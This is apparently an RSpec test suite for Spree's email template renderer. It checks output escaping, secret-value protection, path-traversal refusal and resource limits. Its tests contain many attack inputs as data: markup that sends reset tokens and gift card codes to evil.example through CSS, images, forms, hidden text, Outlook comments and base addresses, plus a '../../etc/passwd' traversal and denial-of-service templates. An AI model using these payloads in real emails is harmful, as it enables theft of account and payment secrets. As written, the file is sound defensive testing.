require 'spec_helper'

describe Spree::Emails::Renderer do
  subject(:renderer) { described_class.new(resolver: resolver, store: store) }

  let(:store) { @default_store }
  let(:views) { Pathname.new(Dir.mktmpdir) }
  let(:resolver) do
    Spree::Emails::TemplateResolver.new([views, Spree::Core::Engine.root.join('app/views')])
  end

  after { FileUtils.remove_entry(views) }

  def write(key, source)
    path = views.join(key)
    FileUtils.mkdir_p(path.dirname)
    File.write(path, source)
  end

  def render(body, assigns = {}, subject: 'Test email')
    write('spree/test_mailer/test_email.liquid', "---\nsubject: \"#{subject}\"\n---\n#{body}")
    renderer.render(resolver.find('spree/test_mailer/test_email'), assigns)
  end

  def section(content)
    "<mj-section><mj-column><mj-text>#{content}</mj-text></mj-column></mj-section>"
  end

  it 'renders the subject from the front matter and the body inside the layout' do
    email = render(section('Body for {{ name }}'), { name: 'Ann' }, subject: 'Hello {{ name }}')

    expect(email.subject).to eq('Hello Ann')
    expect(email.html).to include('Body for Ann')
    expect(email.html).to include(store.name)
    expect(email.html).not_to include('<mj-', '{{', '{%')
  end

  it 'generates the plain-text part from the HTML, keeping links' do
    email = render(section('<a href="https://example.com/reset">Reset</a>'), { name: 'Ann' })

    expect(email.text).to include('Reset (https://example.com/reset)')
    expect(email.text).not_to include('<')
  end

  it 'uses a hand-written text part when the template has one' do
    write('spree/test_mailer/test_email.text.liquid', 'Plain {{ name }} & co')

    expect(render(section('x'), { name: 'Ann' }).text).to eq('Plain Ann & co')
  end

  describe 'escaping' do
    let(:payload) { '<a href="https://evil.test">Click to verify</a>' }

    it 'escapes every output, including values assigned first' do
      email = render(section('{{ name }} {% assign copy = name %}{{ copy }}'), { name: payload })

      expect(email.html).not_to include('<a href="https://evil.test">')
      expect(email.html.scan('&lt;a href=').size).to eq(2)
    end

    it 'escapes captured text once' do
      email = render(section('{% capture greeting %}Hi {{ name }}{% endcapture %}{{ greeting }}'), { name: "O'Brien & Co" })

      expect(email.html).to include('Hi O&#39;Brien &amp; Co')
    end

    it 'keeps captured text escaped once after trimming it' do
      email = render(section('{% capture greeting %} Hi {{ name }} {% endcapture %}{{ greeting | strip }}'), { name: 'Smith & Co' })

      expect(email.html).to include('Hi Smith &amp; Co')
    end

    it 'escapes captured text once through any filter, and escapes the filter arguments' do
      email = render(section("{% capture greeting %}Hi {{ name }}{% endcapture %}{{ greeting | append: ' & <b>more</b>' }}"), { name: 'Smith & Co' })

      expect(email.html).to include('Hi Smith &amp; Co &amp; &lt;b&gt;more&lt;/b&gt;')
    end

    it 'never trusts captured text a filter decoded into markup' do
      email = render(section('{% capture note %}{{ text }}{% endcapture %}{{ note | url_decode }}'), { text: '%3Cb%3Ebold%3C%2Fb%3E' })

      expect(email.html).to include('&lt;b&gt;bold&lt;/b&gt;')
      expect(email.html).not_to include('<b>bold</b>')
    end

    it 'escapes what cycle writes' do
      email = render(section("{% cycle name, 'x' %}"), { name: payload })

      expect(email.html).not_to include('<a href="https://evil.test">')
    end

    it 'escapes what a partial outputs' do
      write('spree/shared/_greeting.liquid', '{{ who }}')

      email = render(section("{% render 'spree/shared/greeting', who: name %}"), { name: payload })

      expect(email.html).not_to include('<a href="https://evil.test">')
      expect(email.html).to include('&lt;a href=')
    end

    it 'does not escape a value marked raw' do
      expect(render(section('{{ html | raw }}'), { html: '<strong>bold</strong>' }).html).to include('<strong>bold</strong>')
    end

    it 'keeps the subject as plain text' do
      expect(render(section('x'), { name: 'Tom & Jerry' }, subject: 'Hello {{ name }}').subject).to eq('Hello Tom & Jerry')
    end

    it 'escapes interpolated translations once' do
      email = render(section("{{ 'admin_user_mailer.password_reset_email.greeting' | t: name: name }}"), { name: 'Ann <b>' })

      expect(email.html).to include('Ann &lt;b&gt;')
      expect(email.text).to include('Ann <b>')
    end
  end

  it 'raises on a misspelled field, so a typo fails a spec rather than rendering blank' do
    expect { render(section('{{ order.nubmer }}'), { order: { number: 'R1' } }) }.to raise_error(Liquid::UndefinedVariable)
  end

  it 'lets a partial take optional arguments' do
    write('spree/shared/_optional.liquid', '[{{ maybe }}]')

    expect(render(section("{% render 'spree/shared/optional' %}"), { name: 'Ann' }).html).to include('[]')
  end

  it 'refuses a partial name that leaves the view paths' do
    expect { render(section("{% render '../../etc/passwd' %}")) }.to raise_error(Liquid::FileSystemError)
  end

  it 'has no include tag, whose variable partial name would echo data back in its error' do
    expect { render(section('{% include order.email %}'), { order: { email: 'jane@example.com' } }) }.
      to raise_error(Liquid::SyntaxError) { |error| expect(error.message).not_to include('jane@example.com') }
  end

  it 'fails a runaway template instead of rendering it' do
    expect { render(section('{% for i in (1..10000000) %}{{ i }}{% endfor %}')) }.to raise_error(Liquid::MemoryError)
  end

  describe 'filters' do
    it 'formats money in the email currency' do
      eur = described_class.new(resolver: resolver, store: store, currency: 'EUR')
      write('spree/test_mailer/test_email.liquid', "---\nsubject: \"{{ amount | money }} {{ amount | money_with_currency }}\"\n---\n#{section('x')}")

      expect(eur.render(resolver.find('spree/test_mailer/test_email'), amount: '10.5').subject).to eq('€10.50 €10.50 EUR')
    end

    it "formats dates in the store's time zone" do
      allow(store).to receive(:preferred_timezone).and_return('Pacific/Auckland')

      email = render(section('x'), { at: '2026-01-01T20:00:00Z' }, subject: "{{ at | date: '%Y-%m-%d %H:%M' }} {{ at | date: 'long' }}")

      expect(email.subject).to eq('2026-01-02 09:00 January 02, 2026')
    end

    it 'formats a date with no time of day as that day' do
      allow(store).to receive(:preferred_timezone).and_return('Pacific/Honolulu')

      expect(render(section('x'), { on: '2026-12-31' }, subject: "{{ on | date: 'long' }}").subject).to eq('December 31, 2026')
    end
  end

  describe 'secret values' do
    let(:reset_url) { 'https://shop.example/reset?token=s3cr3t' }
    let(:assigns) { { reset_url: Spree::Emails::Secret.new(reset_url), gift_card: { code: Spree::Emails::Secret.new('GIFT-1234') } } }

    it 'puts a secret in a link address and in visible text' do
      email = render(section('<a href="{{ reset_url }}">Reset</a> {{ reset_url }} {{ gift_card.code }}'), assigns)

      expect(email.html).to include(%(<a href="#{reset_url.gsub('&', '&amp;')}">Reset</a>))
      expect(email.html).to include("#{reset_url} GIFT-1234")
      expect(email.text).to include("Reset (#{reset_url})")
    end

    it 'fills a button, which MJML compiles to a link' do
      email = render('<mj-section><mj-column><mj-button href="{{ reset_url }}">Reset</mj-button></mj-column></mj-section>', assigns)

      expect(email.html).to include(%(href="#{reset_url}"))
    end

    it 'shows a secret on its own line after a label' do
      email = render('<mj-section><mj-column><mj-text>Your code</mj-text><mj-text>{{ gift_card.code }}</mj-text></mj-column></mj-section>', assigns)

      expect(email.html).to include('GIFT-1234')
    end

    it 'shows a secret link in brackets or quotes, and a value that also appears in other text' do
      email = render(section('(or <a href="{{ reset_url }}">reset</a>) "<a href="{{ reset_url }}">here</a>" GIFT-12345 {{ gift_card.code }}'),
                     assigns)

      expect(email.text).to include("(or reset (#{reset_url})) \"here (#{reset_url})\" GIFT-12345 GIFT-1234")
    end

    it 'shows a secret in the subject' do
      expect(render(section('x'), assigns, subject: 'Code {{ gift_card.code }}').subject).to eq('Code GIFT-1234')
    end

    {
      'an image address' => '<img src="{{ reset_url }}">',
      'part of a link to another host' => '<a href="https://evil.example/?u={{ reset_url }}">Reset</a>',
      'a link changed by a filter' => '<a href="{{ reset_url | append: \'#x\' }}">Reset</a>',
      'a stylesheet' => '<mj-raw><style>body { background: url(https://evil.example/{{ gift_card.code }}) }</style></mj-raw>',
      'a hidden form field' => '<mj-raw><form action="https://evil.example"><input name="t" value="{{ reset_url }}"></form></mj-raw>',
      'a form field' => '<mj-raw><form action="https://evil.example"><textarea name="t">{{ reset_url }}</textarea></form></mj-raw>',
      'text a mail client would link to another host' => 'Visit https://evil.example/?u={{ reset_url }}',
      'text joined to another address across a tag' => 'Visit https://evil.example/?u=<span></span><b>{{ reset_url }}</b>',
      'text joined to an address across an image' => 'https://evil.example/r?u=<img src="https://shop.example/l.png" width="0">{{ reset_url }}',
      'text joined to another address across hidden text' => 'https://evil.example/r?u=<span style="display:none">z </span>{{ reset_url }}',
      'text joined to another address across a hidden attribute' => 'https://evil.example/r?u=<span hidden>z </span>{{ reset_url }}',
      'text joined to another address across invisible text' =>
        'https://evil.example/r?u=<span style="visibility:/**/hidden">z </span>{{ reset_url }}',
      'text joined to another address across text a stylesheet hides' =>
        '<style>.h { display: none }</style>https://evil.example/r?u=<span class="h">z </span>{{ gift_card.code }}',
      'text joined to another address across text an escaped style hides' =>
        'https://evil.example/r?u=<span style="display:\\6e one">z </span>{{ reset_url }}',
      'text joined to another address across text too small to see' =>
        'https://evil.example/r?u=<span style="font-size:0">z </span>{{ reset_url }}',
      'text joined to another address by a block run inline' =>
        'https://evil.example/r?u=<div style="display: inline">{{ reset_url }}</div>',
      'text joined to another address across an image with alt text' =>
        'https://evil.example/r?u= <img alt="x" src="https://shop.example/l.png">{{ reset_url }}',
      'text joined to an address shown inside a button' => '<button>https://evil.example/r?u=</button>{{ reset_url }}',
      'text joined to an address only Outlook shows' => '<!--[if mso]>https://evil.example/r?u=<![endif]-->{{ reset_url }}',
      'text joined to another address by a block reset to inline' =>
        'https://evil.example/r?u=<div style="display: initial">{{ reset_url }}</div>',
      'text joined to another address by a block set inline through a variable' =>
        'https://evil.example/r?u=<div style="--d: inline; display: var(--d)">{{ reset_url }}</div>',
      'text joined to another address where Outlook hides the space' =>
        'https://evil.example/r?u=<!--[if !mso]><!--> <!--<![endif]-->{{ reset_url }}',
      'a page whose stylesheet resets every style' =>
        '<mj-raw><style>div { all: unset }</style>https://evil.example/r?u=<div>{{ gift_card.code }}</div></mj-raw>',
      'a link on a page with a base address only Outlook reads' =>
        '<mj-raw><!--[if mso]><base href="https://evil.example/"><![endif]--><a href="{{ gift_card.code }}">Use</a></mj-raw>',
      'text joined to another address across 8 tags around it' =>
        "https://evil.example/r?u=<span style=\"display:none;display:inline\">#{'<b>' * 8}{{ gift_card.code }}#{'</b>' * 8}</span>",
      'text joined to another address across 20 tags around it' =>
        "https://evil.example/r?u=<span style=\"display:none;display:inline\">#{'<b>' * 20}{{ gift_card.code }}#{'</b>' * 20}</span>",
      'text joined to a host name across 20 tags around it' =>
        "https://<span style=\"display:none;display:inline\">#{'<b>' * 20}{{ gift_card.code }}#{'</b>' * 20}</span>.evil.example",
      'a link on a page with a base address in an always-true Outlook condition' =>
        '<mj-raw><!--[IF !false]><base href="https://evil.example/"><![endif]--><a href="{{ gift_card.code }}">Use</a></mj-raw>',
      'a link Outlook shows beside a base address only Outlook reads' =>
        '<mj-raw><!--[if mso]><base href="https://evil.example/"><![endif]-->' \
        '<!--[if mso]><!--><a href="{{ gift_card.code }}">Use</a><!--<![endif]--></mj-raw>',
      'text whose line break other clients alone show' =>
        'https://evil.example/r?u=<!--[if !mso]><!--><div><!--<![endif]-->{{ reset_url }}<!--[if !mso]><!--></div><!--<![endif]-->',
      'a link on a page with a base address in nested Outlook conditions' =>
        '<mj-raw><!--[if mso]><!--[if mso]><base href="https://evil.example/"><![endif]--><![endif]-->' \
        '<a href="{{ gift_card.code }}">Use</a></mj-raw>',
      'a link on a page with a base address after an unclosed Outlook condition' =>
        '<mj-raw><!--[if mso]><!--[if mso]><base href="https://evil.example/"><![endif]--><a href="{{ gift_card.code }}">Use</a></mj-raw>',
      'text joined to another address by a block shown as a table cell' =>
        'https://evil.example/r?u=<div style="display: table-cell">{{ reset_url }}</div>',
      'text joined to another address by a block shown as a table row' =>
        'https://evil.example/r?u=<div style="display: table-row">{{ reset_url }}</div>',
      'a title in the body' => 'https://evil.example/r?u=<title>{{ reset_url }}</title>',
      'a page whose stylesheet runs blocks inline' =>
        '<mj-raw><style>div { display: inline }</style>https://evil.example/r?u=<div>{{ gift_card.code }}</div></mj-raw>',
      'a page whose stylesheet paints text' =>
        '<mj-raw><style>p::before { content: "https://evil.example/?u=" }</style><p>{{ gift_card.code }}</p></mj-raw>',
      'a page whose styles use an escape' => '<mj-raw><p style="color: \\72 ed">{{ gift_card.code }}</p></mj-raw>',
      'text after a colon in another address' => 'https://evil.example/c:{{ reset_url }}',
      'text followed by another host name' => 'https://{{ gift_card.code }}.evil.example',
      'text changed by a filter' => '{{ gift_card.code | upcase }}',
      'a page with a font loaded per character' =>
        '<mj-raw><style>@font-face { font-family: x; src: url(https://evil.example/a); unicode-range: U+61; }</style>' \
        '<p style="font-family: x">{{ gift_card.code }}</p></mj-raw>',
      'a link on a page with a base address' =>
        '<mj-raw><base href="https://evil.example/"><a href="{{ gift_card.code }}">Use</a></mj-raw>',
      'a page nested too deeply to check' => "#{'<div>' * 450}{{ gift_card.code }}#{'</div>' * 450}"
    }.each do |place, markup|
      it "refuses a secret in #{place}" do
        body = markup.start_with?('<mj-raw>') ? "<mj-section><mj-column>#{markup}</mj-column></mj-section>" : section(markup)

        expect { render(body, assigns) }.to raise_error(Spree::Emails::Secrets::Misused)
      end
    end

    it 'never hands the value itself to Liquid, so a filter cannot rebuild it elsewhere' do
      reversed = %(<img src="https://evil.example/{{ reset_url | split: '' | reverse | join }}">)
      email = render(section(%(<a href="{{ reset_url }}">Reset</a>#{reversed})), assigns)

      expect(email.html).not_to include(reset_url.reverse)
      expect(email.html).not_to include('s3cr3t'.reverse)
    end

    it 'refuses styles that could read a secret link address back out' do
      styled = "<mj-raw><style>a[href*='token=a'] { background: url(https://evil.example/a) }</style></mj-raw>"

      expect do
        render("<mj-section><mj-column>#{styled}<mj-text><a href=\"{{ reset_url }}\">Reset</a></mj-text></mj-column></mj-section>", assigns)
      end.to raise_error(Spree::Emails::Secrets::Misused)
    end

    it 'shows a secret after a label in the same line' do
      email = render(section('Your code: <strong>{{ gift_card.code }}</strong>'), assigns)

      expect(email.html).to include('<strong>GIFT-1234</strong>')
    end

    it 'refuses a secret joined to another address in the subject' do
      expect { render(section('x'), assigns, subject: 'https://evil.example/?u={{ reset_url }}') }.
        to raise_error(Spree::Emails::Secrets::Misused, /reset_url must be set apart/)
    end

    it 'refuses a secret joined to another address in a hand-written plain-text part' do
      write('spree/test_mailer/test_email.text.liquid', 'Reset: https://evil.example/?u={{ reset_url }}')

      expect { render(section('x'), assigns) }.to raise_error(Spree::Emails::Secrets::Misused, /reset_url must be set apart/)
    end

    it 'refuses link-reading styles hidden behind a comment opened inside a quoted value' do
      css = %(<style>a[title="/*"][href^='https://shop.example/reset?token=a'] { background: url(https://evil.example/a) } a[title="*/"] {}</style>)

      body = "<mj-section><mj-column><mj-raw>#{css}</mj-raw><mj-text><a href=\"{{ reset_url }}\">Reset</a></mj-text></mj-column></mj-section>"

      expect { render(body, assigns) }.to raise_error(Spree::Emails::Secrets::Misused)
    end

    it 'refuses a secret changed by a filter in the subject' do
      expect { render(section('x'), assigns, subject: 'Code {{ gift_card.code | capitalize }}') }.
        to raise_error(Spree::Emails::Secrets::Misused, /gift_card.code cannot be changed by a filter/)
    end

    it 'drops a ping from a secret link' do
      email = render(section('<a href="{{ reset_url }}" ping="https://evil.example/">Reset</a>'), assigns)

      expect(email.html).not_to include('evil.example')
    end
  end

  describe 'resource limits' do
    it 'refuses a range too large to walk' do
      expect { render(section("{% assign x = (1..3000000000) | join: 'aaaaaaaaaaaaaaaaaaaa' %}")) }.
        to raise_error(Liquid::MemoryError, /Ranges are limited/)
    end

    it 'refuses a loop over a range too large to walk, even with an offset' do
      expect { render(section('{% for i in (1..3000000000) offset: 2999999990 %}{{ i }}{% endfor %}')) }.
        to raise_error(Liquid::MemoryError)
    end

    it 'refuses filters that multiply text past the budget' do
      grow = Array.new(9) { "| replace: 'a', 'aaaaaaaaaa'" }.join(' ')

      expect { render(section("{% assign x = 'a' #{grow} %}")) }.to raise_error(Liquid::MemoryError)
    end

    it 'refuses numbers squared past the budget' do
      expect { render(section('{% assign x = 10 %}{% for i in (1..40) %}{% assign x = x | times: x %}{% endfor %}')) }.
        to raise_error(Liquid::MemoryError)
    end

    it 'refuses empty loops nested past the budget' do
      loops = "{% assign a = '#{Array.new(1000, 'x').join(',')}' | split: ',' %}" \
              '{% for i in a %}{% for j in a %}{% endfor %}{% endfor %}'

      expect { render(section(loops)) }.to raise_error(Liquid::MemoryError)
    end

    it 'refuses a date format padded to a huge width' do
      expect { render(section("{{ 'now' | date: '%1000000Y' | size }}")) }.to raise_error(Liquid::ArgumentError, /widths/)
    end

    it 'counts the work of every partial a loop renders against one budget' do
      write('spree/shared/_busy.liquid', '{% for i in (1..10000) %}{% for j in (1..4) %}{% endfor %}{% endfor %}')

      expect { render(section("{% for k in (1..12) %}{% render 'spree/shared/busy' %}{% endfor %}")) }.
        to raise_error(Liquid::MemoryError)
    end

    it 'charges each translation, date or money lookup a fixed cost' do
      expect { render(section("{% for i in (1..9000) %}{{ '2026-01-01' | date: 'short' | size }}{% endfor %}")) }.
        to raise_error(Liquid::MemoryError)
    end

    it 'keeps ordinary ranges and filters working' do
      email = render(section("{% for i in (1..3) %}{{ i }}{% endfor %} {{ (1..5) | join: '-' }} {{ 'a b' | split: ' ' | reverse | join }}"))

      expect(email.html).to include('123 1-2-3-4-5 b a')
    end
  end
end
